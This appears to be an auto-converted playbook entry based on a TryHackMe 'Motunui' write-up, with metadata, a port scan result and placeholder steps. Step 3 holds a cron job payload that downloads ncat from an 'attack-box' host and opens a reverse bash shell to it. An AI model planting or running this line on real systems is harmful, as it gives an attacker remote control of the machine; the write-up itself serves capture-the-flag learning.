---
id: challenge-motunui-44f38b
name: Motunui
description: Public tryhackme write-up for Motunui.
category: forensics
triggers: [motunui, network_forensics, tryhackme]
tools: [gobuster, ffuf, wget, file, wireshark]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: chrispritchard-ctf-writeups-44cc7f8f0cbe
source_type: challenge
version: 1.0.0
level: technique
depends_on: [forensics-category-overview]
references: [skill:forensics-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Motunui

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `chrispritchard-ctf-writeups-44cc7f8f0cbe.json` (`TECH-31D1381CAC263893`)
**Source validation:** `imported`

## When to use

- Motunui
- network_forensics
- TryHackMe

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** 22/tcp open ssh syn-ack OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0) 80/tcp open http syn-ack Apache httpd 2.4.29 ((Ubuntu)) 139/tcp open netbios-ssn syn-ack Samba smbd 3.X - 4.X (workgroup: WORKGROUP) 445/tcp open netbios-ssn syn-ack Samba smbd 3.X - 4.X (workgroup: WORKGROUP) 3000/tcp open ppp? syn-ack 5000/tcp open ssl/http syn-ack Node.js (Express middleware)

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: { "job":"* * * * * echo \"They have stolen the heart from inside you, but that does not define you\" > /tmp/quote" }

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: { "job":"* * * * * wget http://attack-box/ncat && chmod +x ncat && ./ncat -e /bin/bash attack-box" }

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
